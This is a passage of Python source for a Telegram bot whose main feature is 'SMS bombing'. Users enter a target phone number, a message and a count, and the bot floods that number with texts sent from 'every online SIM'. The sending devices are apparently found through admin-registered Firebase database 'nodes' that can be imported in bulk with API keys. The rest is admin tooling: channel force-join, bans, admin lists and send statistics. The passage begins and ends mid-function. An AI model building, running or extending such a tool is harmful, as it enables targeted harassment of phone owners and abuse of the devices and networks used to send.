    await msg.answer(sc(f"ᴀɴɪᴍᴀᴛᴇᴅ ᴇᴍᴏᴊɪ: {'ᴏɴ' if USE_PREMIUM_EMOJI else 'ᴏꜰꜰ'}"),
                     parse_mode=ParseMode.HTML)


@R.message(Command("emojitest"))
async def cmd_emojitest(msg: types.Message) -> None:
    """Walks every id through a real message and a real button face."""
    if not is_admin(msg.from_user.id, load()):
        return await msg.answer(f"{pe('ban')} {sc('ᴀᴅᴍɪɴꜱ ᴏɴʟʏ.')}", parse_mode=ParseMode.HTML)
    ok, bad = [], []
    for key, (glyph, eid) in EMOJI.items():
        if not eid:
            continue
        try:
            await msg.answer(
                f'<tg-emoji emoji-id="{eid}">{glyph}</tg-emoji> <code>{key}</code>',
                reply_markup=kb([[b("ᴛᴇꜱᴛ", "noop", P, key)]]),
                parse_mode=ParseMode.HTML)
            ok.append(key)
        except TelegramBadRequest:
            bad.append(key)
    tail = f"\n<code>{', '.join(bad)}</code>" if bad else ""
    await msg.answer(sc(f"ᴏᴋ: {len(ok)} · ʙᴀᴅ: {len(bad)}") + tail, parse_mode=ParseMode.HTML)


@R.callback_query(F.data == "noop")
async def cb_noop(cq: types.CallbackQuery) -> None:
    await cq.answer(sc("ᴛᴇꜱᴛ"))


@R.callback_query(F.data == "fj:verify")
async def cb_fj_verify(cq: types.CallbackQuery, state: FSMContext) -> None:
    channels = load().get("force_join", [])
    if await check_fj(cq.bot, cq.from_user.id, channels):
        await cq.answer("✅ ᴠᴇʀɪꜰɪᴇᴅ")
        await cb_home(cq, state)
    else:
        await cq.answer("❌ ɴᴏᴛ ᴊᴏɪɴᴇᴅ ʏᴇᴛ.", show_alert=True)


@R.callback_query(F.data == "home")
async def cb_home(cq: types.CallbackQuery, state: FSMContext) -> None:
    await state.clear()
    uid = cq.from_user.id
    data = load()
    channels = data.get("force_join", [])
    if not await check_fj(cq.bot, uid, channels):
        return await send_fj_ui(cq, channels)
    await cq.message.edit_text(home_text(data), reply_markup=main_menu(uid, data),
                               parse_mode=ParseMode.HTML, link_preview_options=NO_PREVIEW)


@R.callback_query(F.data == "help:show")
async def cb_help(cq: types.CallbackQuery) -> None:
    await cq.answer()
    await cq.message.edit_text(
        styled_box("ᴏᴘᴇʀᴀᴛɪɴɢ ɢᴜɪᴅᴇ", (
            f"1️⃣ {sc('ᴛᴀᴘ ꜱᴛᴀʀᴛ ʙᴏᴍʙɪɴɢ')}\n"
            f"2️⃣ {sc('ꜱᴇɴᴅ ɴᴜᴍʙᴇʀ ᴡɪᴛʜ ᴄᴏᴜɴᴛʀʏ ᴄᴏᴅᴇ')}\n"
            f"3️⃣ {sc('ꜱᴇɴᴅ ᴛʜᴇ ꜱᴍꜱ ʙᴏᴅʏ')}\n"
            f"4️⃣ {sc('ꜱᴇɴᴅ ᴛʜᴇ ᴄᴏᴜɴᴛ')}\n"
            f"5️⃣ {sc('ᴄᴏɴꜰɪʀᴍ ᴀɴᴅ ʟᴀᴜɴᴄʜ')}\n\n"
            f"{pe('bolt')} {sc('ꜱᴇɴᴅꜱ ꜱᴘʀᴇᴀᴅ ᴏᴠᴇʀ ᴇᴠᴇʀʏ ᴏɴʟɪɴᴇ ꜱɪᴍ')}\n"
            f"{pe('cal')} {sc('ᴜꜱᴇ ᴛʜᴇ ꜱᴄʜᴇᴅᴜʟᴇʀ ꜰᴏʀ ᴅᴇʟᴀʏᴇᴅ ʀᴜɴꜱ')}\n"
            f"{pe('ban')} {sc('/stop ᴄᴀɴᴄᴇʟꜱ ɪɴꜱᴛᴀɴᴛʟʏ')}"), "info"),
        reply_markup=back(), parse_mode=ParseMode.HTML)


# ── Bombing flow ───────────────────────────────────────────
@R.callback_query(F.data == "bomb:start")
async def cb_bomb_start(cq: types.CallbackQuery, state: FSMContext) -> None:
    uid = cq.from_user.id
    data = load()
    if not await check_fj(cq.bot, uid, data.get("force_join", [])):
        return await send_fj_ui(cq, data.get("force_join", []))
    if not data.get("firebases"):
        return await cq.answer("❌ ɴᴏ ɴᴏᴅᴇꜱ ᴄᴏɴꜰɪɢᴜʀᴇᴅ.", show_alert=True)
    await state.set_state(Form.bomb_number)
    await cq.message.edit_text(
        styled_box("ꜱᴛᴇᴘ 1/3 · ᴛᴀʀɢᴇᴛ", (
            f"{pe('mail')} {sc('ꜱᴇɴᴅ ᴛʜᴇ ᴘʜᴏɴᴇ ɴᴜᴍʙᴇʀ')}\n\n"
            f"{sc('ꜰᴏʀᴍᴀᴛ')}: <code>+919876543210</code>\n\n"
            f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "mail"),
        reply_markup=cancel_kb(), parse_mode=ParseMode.HTML)


@R.message(Form.bomb_number)
async def bomb_number(msg: types.Message, state: FSMContext) -> None:
    number = msg.text.strip()
    if not re.fullmatch(r'\+?[0-9]{8,15}', number):
        return await msg.answer(f"{pe('cross')} {sc('ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ. ᴛʀʏ +919876543210')}",
                                parse_mode=ParseMode.HTML)
    await state.update_data(number=number)
    await state.set_state(Form.bomb_message)
    await msg.answer(styled_box("ꜱᴛᴇᴘ 2/3 · ᴍᴇꜱꜱᴀɢᴇ", (
        f"{pe('doc')} {sc('ꜱᴇɴᴅ ᴛʜᴇ ꜱᴍꜱ ʙᴏᴅʏ')}\n\n"
        f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "sparkle"),
        reply_markup=cancel_kb(), parse_mode=ParseMode.HTML)


@R.message(Form.bomb_message)
async def bomb_message(msg: types.Message, state: FSMContext) -> None:
    if not msg.text or not msg.text.strip():
        return await msg.answer(f"{pe('cross')} {sc('ᴍᴇꜱꜱᴀɢᴇ ᴄᴀɴ’ᴛ ʙᴇ ᴇᴍᴘᴛʏ.')}",
                                parse_mode=ParseMode.HTML)
    await state.update_data(message=msg.text.strip())
    await state.set_state(Form.bomb_count)
    await msg.answer(styled_box("ꜱᴛᴇᴘ 3/3 · ᴄᴏᴜɴᴛ", (
        f"{pe('refresh')} {sc('ʜᴏᴡ ᴍᴀɴʏ ꜱᴍꜱ?')}\n"
        f"{sc('ᴍᴀx')}: <b>{MAX_COUNT}</b>\n\n"
        f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "bolt"),
        reply_markup=cancel_kb(), parse_mode=ParseMode.HTML)


@R.message(Form.bomb_count)
async def bomb_count(msg: types.Message, state: FSMContext) -> None:
    try:
        count = int(msg.text.strip())
    except Exception:
        return await msg.answer(f"{pe('cross')} {sc('ᴇɴᴛᴇʀ ᴀ ᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ.')}",
                                parse_mode=ParseMode.HTML)
    if not 1 <= count <= MAX_COUNT:
        return await msg.answer(f"{pe('cross')} {sc(f'ʀᴀɴɢᴇ ɪꜱ 1–{MAX_COUNT}.')}",
                                parse_mode=ParseMode.HTML)

    data = await state.get_data()
    await state.update_data(count=count)
    await msg.answer(
        styled_box("ᴄᴏɴꜰɪʀᴍ", (
            f"{pe('mail')} <code>{esc(data.get('number'))}</code>\n"
            f"{pe('doc')} <code>{esc(data.get('message', '')[:40])}</code>\n"
            f"{pe('refresh')} <b>{count}</b>\n\n"
            f"<b>{sc('ʟᴀᴜɴᴄʜ?')}</b>"), "rocket"),
        reply_markup=kb([[b("ʟᴀᴜɴᴄʜ", "bomb:go", S, "rocket")],
                        [b("ᴄᴀɴᴄᴇʟ", "home", D, "cross")]]),
        parse_mode=ParseMode.HTML)


@R.callback_query(F.data == "bomb:go")
async def cb_bomb_go(cq: types.CallbackQuery, state: FSMContext) -> None:
    data = await state.get_data()
    number, message, count = data.get("number"), data.get("message"), data.get("count")
    await state.clear()
    if not (number and message and count):
        return await cq.answer("❌ ꜱᴛᴀᴛᴇ ʟᴏꜱᴛ, ꜱᴛᴀʀᴛ ᴀɢᴀɪɴ.", show_alert=True)
    await cq.answer("💣 ʟᴀᴜɴᴄʜᴇᴅ")
    await cq.message.edit_text(f"{pe('hourglass')} {sc('ɪɴɪᴛɪᴀʟɪꜱɪɴɢ...')}",
                               parse_mode=ParseMode.HTML)
    await start_bombing(cq.bot, cq.from_user.id, number, message, int(count))


# ── Live status ────────────────────────────────────────────
async def render_status(cq: types.CallbackQuery, back_cb: str) -> None:
    data = load()
    if not data.get("firebases"):
        return await cq.answer("❌ ɴᴏ ɴᴏᴅᴇꜱ.", show_alert=True)
    await cq.answer("📡 ꜱᴄᴀɴɴɪɴɢ...")
    await animate(cq.message, sc("ꜱʏɴᴄɪɴɢ..."), 6)
    devices = await discover_all_devices(data["firebases"])
    body = f"{pe('robot')} {sc('ᴛᴏᴛᴀʟ')}: <b>{len(devices)}</b>\n\n"
    for i, fb in enumerate(data["firebases"]):
        online = sum(1 for d in devices if d["fb_id"] == fb["id"])
        body += f"{pe('fire')} {sc('ɴᴏᴅᴇ')} #{i + 1}: {pe('check')} <b>{online}</b>\n"
    body += f"\n{pe('clock')} {datetime.now():%H:%M:%S}"
    await cq.message.edit_text(styled_box("ʟɪᴠᴇ ᴛᴇʟᴇᴍᴇᴛʀʏ", body, "mega"),
                               reply_markup=back(back_cb), parse_mode=ParseMode.HTML)


@R.callback_query(F.data == "status:show")
async def cb_status(cq: types.CallbackQuery) -> None:
    await render_status(cq, "home")


@R.callback_query(F.data == "admin:status")
async def cb_admin_status(cq: types.CallbackQuery) -> None:
    await render_status(cq, "admin:panel")


# ── Personal stats ─────────────────────────────────────────
@R.callback_query(F.data == "stats:show")
async def cb_stats(cq: types.CallbackQuery) -> None:
    st = _status.get(cq.from_user.id, {})
    if st.get("running"):
        body = (
            f"{pe('mail')} <code>{esc(st.get('number', '?'))}</code>\n"
            f"{pe('check')} {sc('ꜱᴇɴᴛ')}: <b>{st.get('sent', 0)}</b>\n"
            f"{pe('cross')} {sc('ꜰᴀɪʟᴇᴅ')}: <b>{st.get('failed', 0)}</b>\n"
            f"{pe('chart')} <code>{bar(st.get('sent', 0) + st.get('failed', 0), st.get('total', 1))}</code>\n"
            f"{pe('clock')} {int(time.time() - st.get('start', time.time()))}s")
        text = styled_box("ᴀᴄᴛɪᴠᴇ ʀᴜɴ", body, "bolt")
    else:
        g = load().get("stats", {})
        text = styled_box("ɢʟᴏʙᴀʟ ᴄᴏᴜɴᴛᴇʀꜱ", (
            f"{pe('check')} {sc('ꜱᴇɴᴛ')}: <b>{g.get('total_sent', 0)}</b>\n"
            f"{pe('cross')} {sc('ꜰᴀɪʟᴇᴅ')}: <b>{g.get('total_failed', 0)}</b>\n"
            f"{pe('comet')} {sc('ʀᴜɴꜱ')}: <b>{g.get('total_bombings', 0)}</b>"), "chart")
    await cq.message.edit_text(text, reply_markup=back(), parse_mode=ParseMode.HTML)


# ── Admin console ──────────────────────────────────────────
@R.callback_query(F.data == "admin:panel")
async def cb_admin_panel(cq: types.CallbackQuery) -> None:
    data = load()
    if not is_admin(cq.from_user.id, data):
        return await cq.answer("🚫 ᴀᴅᴍɪɴꜱ ᴏɴʟʏ.", show_alert=True)
    pending = len([s for s in data.get("schedules", []) if s.get("status") == "pending"])
    await cq.message.edit_text(
        styled_box("ᴀᴅᴍɪɴ ᴄᴏɴꜱᴏʟᴇ", (
            f"{pe('fire')} {sc('ɴᴏᴅᴇꜱ')}: <b>{len(data.get('firebases', []))}</b>\n"
            f"{pe('cal')} {sc('ᴘᴇɴᴅɪɴɢ ᴊᴏʙꜱ')}: <b>{pending}</b>\n"
            f"{pe('users')} {sc('ᴀᴅᴍɪɴꜱ')}: <b>{len(data.get('admins', []))}</b>\n"
            f"{pe('ban')} {sc('ʙᴀɴɴᴇᴅ')}: <b>{len(data.get('banned', []))}</b>"), "shield"),
        reply_markup=admin_menu(data), parse_mode=ParseMode.HTML)


# ── Force join admin ───────────────────────────────────────
@R.callback_query(F.data == "admin:fj")
async def cb_admin_fj(cq: types.CallbackQuery) -> None:
    data = load()
    channels = data.get("force_join", [])
    body = f"{sc('ᴄʜᴀɴɴᴇʟꜱ')}: <b>{len(channels)}/{MAX_FJ}</b>\n\n"
    rows = []
    for i, ch in enumerate(channels):
        body += f"{pe('link')} {i + 1}. <code>{esc(ch)}</code>\n"
    buttons = [b(f"ᴅᴇʟ {i + 1}", f"admin:fj_del:{i}", D, "trash")
               for i in range(len(channels))]
    rows.extend(chunked(buttons, 4))
    if len(channels) < MAX_FJ:
        rows.append([b("ᴀᴅᴅ ᴄʜᴀɴɴᴇʟ", "admin:fj_add", S, "plus")])
    if channels:
        rows.append([b("ᴄʟᴇᴀʀ ᴀʟʟ", "admin:fj_clear", D, "cross")])
    rows.append([b("ʙᴀᴄᴋ", "admin:panel", P, "back")])
    await cq.message.edit_text(styled_box("ꜰᴏʀᴄᴇ ᴊᴏɪɴ", body, "lock"),
                               reply_markup=kb(rows), parse_mode=ParseMode.HTML)


@R.callback_query(F.data == "admin:fj_add")
async def cb_admin_fj_add(cq: types.CallbackQuery, state: FSMContext) -> None:
    await state.set_state(Form.fj_channel)
    await cq.message.edit_text(
        styled_box("ᴀᴅᴅ ᴄʜᴀɴɴᴇʟ", (
            f"{sc('ꜱᴇɴᴅ @ᴜꜱᴇʀɴᴀᴍᴇ ᴏʀ ɪɴᴠɪᴛᴇ ʟɪɴᴋ')}\n"
            f"{sc('ᴏɴᴇ ᴘᴇʀ ʟɪɴᴇ — ᴍᴜʟᴛɪᴘʟᴇ ᴀʟʟᴏᴡᴇᴅ')}\n\n"
            f"<code>@channel1</code>\n<code>@channel2</code>\n\n"
            f"{pe('info')} {sc('ᴄᴀᴘ')}: <b>{MAX_FJ}</b> · "
            f"<i>{sc('ʙᴏᴛ ᴍᴜꜱᴛ ʙᴇ ᴀᴅᴍɪɴ ɪɴ ᴇᴀᴄʜ')}</i>"), "lock"),
        reply_markup=back("admin:fj"), parse_mode=ParseMode.HTML)


@R.message(Form.fj_channel)
async def fj_add(msg: types.Message, state: FSMContext) -> None:
    raw = (msg.text or "").strip()
    if not raw:
        return await msg.answer(f"{pe('cross')} {sc('ꜱᴇɴᴅ @ᴜꜱᴇʀɴᴀᴍᴇ ᴏʀ ᴀɴ ɪɴᴠɪᴛᴇ ʟɪɴᴋ.')}",
                                parse_mode=ParseMode.HTML)

    data = load()
    existing = set(data.get("force_join", []))
    added, dupes, bad = [], [], []

    for line in raw.splitlines():
        ch = line.strip()
        if not ch:
            continue
        if not (ch.startswith("@") or ch.startswith("https://")):
            bad.append(ch)
            continue
        if len(data["force_join"]) >= MAX_FJ:
            bad.append(f"{ch} · ᴄᴀᴘ ʀᴇᴀᴄʜᴇᴅ")
            continue
        try:
            chat = await msg.bot.get_chat(ch)
            resolved = f"@{chat.username}" if chat.username else ch
        except Exception:
            bad.append(ch)
            continue
        if resolved in existing:
            dupes.append(resolved)
            continue
        data["force_join"].append(resolved)
        existing.add(resolved)
        added.append(resolved)

    if added:
        save(data)
    await state.clear()

    body = ""
    if added:
        body += f"{pe('check')} {sc('ᴀᴅᴅᴇᴅ')}: <b>{len(added)}</b>\n"
        body += "".join(f"• <code>{esc(c)}</code>\n" for c in added[:15])
    if dupes:
        body += f"\n{pe('info')} {sc('ᴅᴜᴘʟɪᴄᴀᴛᴇꜱ')}: <b>{len(dupes)}</b>\n"
    if bad:
        body += f"\n{pe('cross')} {sc('ꜱᴋɪᴘᴘᴇᴅ')}: <b>{len(bad)}</b>\n"
        body += "".join(f"• <code>{esc(c)}</code>\n" for c in bad[:10])
    if not body:
        body = f"{pe('info')} {sc('ɴᴏᴛʜɪɴɢ ᴛᴏ ᴀᴅᴅ.')}\n"

    body += f"\n{sc('ᴛᴏᴛᴀʟ')}: <b>{len(data['force_join'])}/{MAX_FJ}</b>"
    await msg.answer(styled_box("ᴄʜᴀɴɴᴇʟꜱ", body, "lock"),
                     reply_markup=admin_menu(data), parse_mode=ParseMode.HTML)


@R.callback_query(F.data.startswith("admin:fj_del:"))
async def fj_del(cq: types.CallbackQuery) -> None:
    idx = int(cq.data.split(":", 2)[2])
    data = load()
    if 0 <= idx < len(data.get("force_join", [])):
        data["force_join"].pop(idx)
        save(data)
    await cq.answer("🗑 ʀᴇᴍᴏᴠᴇᴅ")
    await cb_admin_fj(cq)


@R.callback_query(F.data == "admin:fj_clear")
async def fj_clear(cq: types.CallbackQuery) -> None:
    data = load()
    data["force_join"] = []
    save(data)
    await cq.answer("🗑 ᴀʟʟ ᴄʜᴀɴɴᴇʟꜱ ᴄʟᴇᴀʀᴇᴅ")
    await cb_admin_fj(cq)


# ── Firebase nodes ─────────────────────────────────────────
@R.callback_query(F.data == "admin:fb_add")
async def cb_fb_add(cq: types.CallbackQuery, state: FSMContext) -> None:
    if not is_admin(cq.from_user.id, load()):
        return await cq.answer("🚫 ᴀᴅᴍɪɴꜱ ᴏɴʟʏ.", show_alert=True)
    await state.set_state(Form.fb_url)
    await cq.message.edit_text(
        styled_box("ᴀᴅᴅ ɴᴏᴅᴇ", (
            f"{sc('ꜱᴇɴᴅ ᴛʜᴇ ʀᴇᴀʟᴛɪᴍᴇ ᴅᴀᴛᴀʙᴀꜱᴇ ᴜʀʟ')}\n\n"
            f"<code>https://project.firebaseio.com</code>\n\n"
            f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "fire"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.fb_url)
async def fb_url(msg: types.Message, state: FSMContext) -> None:
    url = msg.text.strip()
    if not url.startswith("https://"):
        return await msg.answer(f"{pe('cross')} {sc('ᴜʀʟ ᴍᴜꜱᴛ ꜱᴛᴀʀᴛ ᴡɪᴛʜ https://')}",
                                parse_mode=ParseMode.HTML)
    await state.update_data(fb_url=url.rstrip("/"))
    await state.set_state(Form.fb_api)
    await msg.answer(styled_box("ᴀᴅᴅ ɴᴏᴅᴇ", (
        f"{pe('key')} {sc('ꜱᴇɴᴅ ᴛʜᴇ ᴀᴘɪ ᴋᴇʏ ᴏʀ')} <code>skip</code>"), "key"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.fb_api)
async def fb_api(msg: types.Message, state: FSMContext) -> None:
    key = msg.text.strip()
    key = "" if key.lower() == "skip" else key
    data = await state.get_data()
    store = load()
    store["firebases"].append({"id": new_node_id({f["id"] for f in store["firebases"]}),
                               "url": data["fb_url"], "api_key": key})
    save(store)
    await state.clear()
    await msg.answer(f"{pe('check')} {sc('ɴᴏᴅᴇ ʀᴇɢɪꜱᴛᴇʀᴇᴅ.')}",
                     reply_markup=admin_menu(store), parse_mode=ParseMode.HTML)


# ── Bulk node import ───────────────────────────────────────
@R.callback_query(F.data == "admin:fb_import")
async def cb_fb_import(cq: types.CallbackQuery, state: FSMContext) -> None:
    if not is_admin(cq.from_user.id, load()):
        return await cq.answer("🚫 ᴀᴅᴍɪɴꜱ ᴏɴʟʏ.", show_alert=True)
    await state.set_state(Form.fb_file)
    await cq.message.edit_text(
        styled_box("ɪᴍᴘᴏʀᴛ ɴᴏᴅᴇꜱ", (
            f"{sc('ᴜᴘʟᴏᴀᴅ ᴀ .ᴛxᴛ ꜰɪʟᴇ ᴏʀ ᴘᴀꜱᴛᴇ ʟɪɴᴇꜱ')}\n"
            f"{sc('ᴏɴᴇ ɴᴏᴅᴇ ᴘᴇʀ ʟɪɴᴇ')}\n\n"
            f"<code>https://a.firebaseio.com</code>\n"
            f"<code>https://b.firebaseio.com|API_KEY</code>\n\n"
            f"{pe('info')} {sc('ᴋᴇʏ ɪꜱ ᴏᴘᴛɪᴏɴᴀʟ · ᴅᴜᴘʟɪᴄᴀᴛᴇꜱ ꜱᴋɪᴘᴘᴇᴅ')}\n"
            f"{pe('info')} {sc('ᴄᴀᴘ')}: <b>{MAX_NODES}</b> {sc('ɴᴏᴅᴇꜱ')} · "
            f"<b>{MAX_UPLOAD_BYTES // 1024}KB</b>\n\n"
            f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "download"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


async def _import_nodes(msg: types.Message, state: FSMContext, lines: List[str]) -> None:
    store = load()
    existing = {fb["url"] for fb in store.get("firebases", [])}
    taken_ids = {fb["id"] for fb in store.get("firebases", [])}
    added = dupes = invalid = 0

    for line in lines:
        if len(store["firebases"]) >= MAX_NODES:
            break
        node = parse_node_line(line)
        if not node:
            if line.strip():
                invalid += 1
            continue
        if node["url"] in existing:
            dupes += 1
            continue
        store["firebases"].append({
            "id": new_node_id(taken_ids),
            "url": node["url"],
            "api_key": node["api_key"],
        })
        existing.add(node["url"])
        added += 1

    if added:
        save(store)
    await state.clear()

    body = (
        f"{pe('check')} {sc('ɪᴍᴘᴏʀᴛᴇᴅ')}: <b>{added}</b>\n"
        f"{pe('info')} {sc('ᴅᴜᴘʟɪᴄᴀᴛᴇꜱ')}: <b>{dupes}</b>\n"
        f"{pe('cross')} {sc('ɪɴᴠᴀʟɪᴅ')}: <b>{invalid}</b>\n\n"
        f"{sc('ᴛᴏᴛᴀʟ ɴᴏᴅᴇꜱ')}: <b>{len(store['firebases'])}/{MAX_NODES}</b>")
    await msg.answer(styled_box("ɪᴍᴘᴏʀᴛ ᴅᴏɴᴇ", body,
                                "check" if added else "warn"),
                     reply_markup=admin_menu(store), parse_mode=ParseMode.HTML)


@R.message(Form.fb_file, F.document)
async def fb_import_doc(msg: types.Message, state: FSMContext) -> None:
    doc = msg.document
    name = (doc.file_name or "").lower()
    if doc.file_size and doc.file_size > MAX_UPLOAD_BYTES:
        return await msg.answer(
            f"{pe('cross')} {sc('ꜰɪʟᴇ ᴛᴏᴏ ʙɪɢ')} — "
            f"{sc('ᴍᴀx')} <b>{MAX_UPLOAD_BYTES // 1024}KB</b>.", parse_mode=ParseMode.HTML)
    if name and not name.endswith((".txt", ".text", ".csv", ".list")):
        return await msg.answer(
            f"{pe('cross')} {sc('ᴜɴꜱᴜᴘᴘᴏʀᴛᴇᴅ ᴛʏᴘᴇ. ꜱᴇɴᴅ ᴀ .ᴛxᴛ ꜰɪʟᴇ.')}",
            parse_mode=ParseMode.HTML)

    buf = io.BytesIO()
    try:
        await msg.bot.download(doc, destination=buf)
        text = buf.getvalue().decode("utf-8", "ignore")
    except Exception as exc:
        log.error("import download failed: %s", exc)
        return await msg.answer(f"{pe('cross')} {sc('ᴅᴏᴡɴʟᴏᴀᴅ ꜰᴀɪʟᴇᴅ.')}",
                                parse_mode=ParseMode.HTML)

    lines = text.splitlines()
    if not lines:
        return await msg.answer(f"{pe('cross')} {sc('ꜰɪʟᴇ ɪꜱ ᴇᴍᴘᴛʏ.')}",
                                parse_mode=ParseMode.HTML)
    await _import_nodes(msg, state, lines)


@R.message(Form.fb_file, F.text)
async def fb_import_text(msg: types.Message, state: FSMContext) -> None:
    await _import_nodes(msg, state, msg.text.splitlines())


@R.callback_query(F.data == "admin:fb_list")
async def cb_fb_list(cq: types.CallbackQuery) -> None:
    data = load()
    fbs = data.get("firebases", [])
    if not fbs:
        return await cq.answer("❌ ɴᴏ ɴᴏᴅᴇꜱ.", show_alert=True)
    body = "\n".join(
        f"{pe('fire')} {sc('ɴᴏᴅᴇ')} #{i + 1} · {pe('key')} "
        f"{pe('check') if fb.get('api_key') else pe('cross')}"
        for i, fb in enumerate(fbs))
    buttons = [b(f"ᴅᴇʟ {i + 1}", f"admin:fb_del:{fb['id']}", D, "trash")
               for i, fb in enumerate(fbs)]
    rows = chunked(buttons, 5)
    rows.append([b("ʙᴀᴄᴋ", "admin:panel", P, "back")])
    await cq.message.edit_text(styled_box("ɴᴏᴅᴇ ʀᴇɢɪꜱᴛʀʏ", body, "fire"),
                               reply_markup=kb(rows), parse_mode=ParseMode.HTML)


@R.callback_query(F.data.startswith("admin:fb_del:"))
async def cb_fb_del(cq: types.CallbackQuery) -> None:
    fb_id = cq.data.split(":", 2)[2]
    data = load()
    data["firebases"] = [fb for fb in data.get("firebases", []) if fb["id"] != fb_id]
    save(data)
    await cq.answer("🗑 ɴᴏᴅᴇ ᴅᴇʟᴇᴛᴇᴅ")
    await cb_fb_list(cq)


# ── Admins ─────────────────────────────────────────────────
@R.callback_query(F.data == "admin:admins")
async def cb_admins(cq: types.CallbackQuery) -> None:
    data = load()
    admins = data.get("admins", [])
    body = "\n".join(
        f"{pe('crown')} <code>{a}</code> · ᴏᴡɴᴇʀ" if a == OWNER_ID
        else f"{pe('profile')} <code>{a}</code>"
        for a in admins)
    buttons = [b(f"ʀᴇᴍᴏᴠᴇ {a}", f"admin:admin_del:{a}", D, "trash")
               for a in admins if a != OWNER_ID]
    rows = chunked(buttons)
    rows.append([b("ᴀᴅᴅ ᴀᴅᴍɪɴ", "admin:admin_add", S, "plus")])
    rows.append([b("ʙᴀᴄᴋ", "admin:panel", P, "back")])
    await cq.message.edit_text(styled_box("ᴀᴅᴍɪɴ ʀᴏꜱᴛᴇʀ", body or "—", "shield"),
                               reply_markup=kb(rows), parse_mode=ParseMode.HTML)


@R.callback_query(F.data == "admin:admin_add")
async def cb_admin_add(cq: types.CallbackQuery, state: FSMContext) -> None:
    await state.set_state(Form.admin_id)
    await cq.message.edit_text(styled_box("ᴀᴅᴅ ᴀᴅᴍɪɴ", (
        f"{sc('ꜱᴇɴᴅ ᴛʜᴇ ᴛᴇʟᴇɢʀᴀᴍ ᴜꜱᴇʀ ɪᴅ')}\n\n"
        f"<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "shield"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.admin_id)
async def admin_add(msg: types.Message, state: FSMContext) -> None:
    try:
        uid = int(msg.text.strip())
    except Exception:
        return await msg.answer(f"{pe('cross')} {sc('ɪɴᴠᴀʟɪᴅ ᴜꜱᴇʀ ɪᴅ.')}",
                                parse_mode=ParseMode.HTML)
    data = load()
    if uid not in data["admins"]:
        data["admins"].append(uid)
        save(data)
    await state.clear()
    await msg.answer(f"{pe('check')} <code>{uid}</code> {sc('ɪꜱ ɴᴏᴡ ᴀɴ ᴀᴅᴍɪɴ.')}",
                     reply_markup=admin_menu(data), parse_mode=ParseMode.HTML)


@R.callback_query(F.data.startswith("admin:admin_del:"))
async def admin_del(cq: types.CallbackQuery) -> None:
    uid = int(cq.data.split(":", 2)[2])
    data = load()
    if uid == OWNER_ID:
        return await cq.answer("❌ ᴄᴀɴ’ᴛ ʀᴇᴍᴏᴠᴇ ᴛʜᴇ ᴏᴡɴᴇʀ.", show_alert=True)
    if uid in data["admins"]:
        data["admins"].remove(uid)
        save(data)
    await cq.answer("🗑 ʀᴇᴍᴏᴠᴇᴅ")
    await cb_admins(cq)


# ── Ban / unban ────────────────────────────────────────────
@R.callback_query(F.data == "admin:ban")
async def cb_ban(cq: types.CallbackQuery, state: FSMContext) -> None:
    await state.set_state(Form.ban_id)
    await cq.message.edit_text(styled_box("ʙᴀɴ ᴜꜱᴇʀ", (
        f"{sc('ꜱᴇɴᴅ ᴛʜᴇ ᴜꜱᴇʀ ɪᴅ')}\n\n<i>{sc('/cancel ᴛᴏ ᴀʙᴏʀᴛ')}</i>"), "cross"),
        reply_markup=cancel_kb("admin:panel"), parse_mode=ParseMode.HTML)


@R.message(Form.ban_id)
async def ban_user(msg: types.Message, state: FSMContext) -> None:
    try:
        uid = int(msg.text.strip())
    except Exception:
        return await msg.answer(f"{pe('cross')} {sc('ɪɴᴠᴀʟɪᴅ ᴜꜱᴇʀ ɪᴅ.')}",
                                parse_mode=ParseMode.HTML)
    data = load()
    if uid not in data["banned"]:
        data["banned"].append(uid)
        save(data)
    await state.clear()
    await msg.answer(f"{pe('ban')} <code>{uid}</code> {sc('ʙᴀɴɴᴇᴅ.')}",
                     reply_markup=admin_menu(data), parse_mode=ParseMode.HTML)


@R.callback_query(F.data == "admin:unban")
async def cb_unban(cq: types.CallbackQuery) -> None:
    data = load()
    banned = data.get("banned", [])
    if not banned:
        return await cq.answer("✅ ɴᴏ ʙᴀɴɴᴇᴅ ᴜꜱᴇʀꜱ.", show_alert=True)
    rows = [[b(f"ᴜɴʙᴀɴ {u}", f"admin:unban_do:{u}", S, "check")] for u in banned]
    rows.append([b("ʙᴀᴄᴋ", "admin:panel", P, "back")])
    await cq.message.edit_text(styled_box("ᴜɴʙᴀɴ", sc("ᴛᴀᴘ ᴀ ᴜꜱᴇʀ:"), "check"),
                               reply_markup=kb(rows), parse_mode=ParseMode.HTML)


@R.callback_query(F.data.startswith("admin:unban_do:"))
async def unban_do(cq: types.CallbackQuery) -> None:
    uid = int(cq.data.split(":", 2)[2])
    data = load()
    if uid in data["banned"]:
        data["banned"].remove(uid)
        save(data)
    await cq.answer(f"✅ {uid} ᴜɴʙᴀɴɴᴇᴅ.", show_alert=True)
    await cb_unban(cq)


# ── Global stats ───────────────────────────────────────────
@R.callback_query(F.data == "admin:stats")
async def cb_admin_stats(cq: types.CallbackQuery) -> None:
    data = load()
    st = data.get("stats", {})
    total = st.get("total_sent", 0) + st.get("total_failed", 0)
    rate = round(st.get("total_sent", 0) / total * 100, 1) if total else 0
    await cq.message.edit_text(
        styled_box("ɢʟᴏʙᴀʟ ᴛᴇʟᴇᴍᴇᴛʀʏ", (
            f"{pe('fire')} {sc('ɴᴏᴅᴇꜱ')}: <b>{len(data.get('firebases', []))}</b>\n"
            f"{pe('cal')} {sc('ᴊᴏʙꜱ')}: <b>{len(data.get('schedules', []))}</b>\n"
            f"{pe('users')} {sc('ᴀᴅᴍɪɴꜱ')}: <b>{len(data.get('admins', []))}</b>\n"
            f"{pe('ban')} {sc('ʙᴀɴɴᴇᴅ')}: <b>{len(data.get('banned', []))}</b>\n\n"
